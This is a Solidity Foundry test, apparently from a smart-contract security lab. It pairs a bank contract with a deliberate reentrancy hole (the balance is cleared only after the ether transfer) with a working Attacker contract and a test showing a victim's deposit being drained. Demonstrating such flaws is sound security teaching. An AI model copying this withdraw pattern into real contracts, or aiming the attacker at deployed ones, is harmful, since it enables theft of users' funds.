// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

/// Bank dari lab browser. Laporannya ada di AUDIT.md, bagian contoh.
contract HypeBank {
    mapping(address => uint256) public balanceOf;

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
    }

    function withdrawAll() external {
        uint256 amount = balanceOf[msg.sender];
        require(amount > 0, "nothing to withdraw");
        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "HYPE transfer failed");
        balanceOf[msg.sender] = 0;
    }
}

contract Attacker {
    HypeBank private immutable bank;

    constructor(HypeBank bank_) {
        bank = bank_;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdrawAll();
    }

    receive() external payable {
        if (address(bank).balance >= msg.value) bank.withdrawAll();
    }
}

contract ExampleTest is Test {
    function test_Example_WithdrawAgainBeforeRecorded() public {
        address ani = makeAddr("ani");
        HypeBank bank = new HypeBank();
        vm.deal(ani, 10 ether);
        vm.prank(ani);
        bank.deposit{value: 10 ether}();

        Attacker attacker = new Attacker(bank);
        attacker.attack{value: 1 ether}();

        // Kerugian korban, dalam angka. Bukan sekadar "fungsinya bisa dipanggil".
        assertEq(address(attacker).balance, 11 ether); // modal 1
        assertEq(address(bank).balance, 0);
        assertEq(bank.balanceOf(ani), 10 ether); // tercatat, tetapi tidak bisa ditarik
    }
}
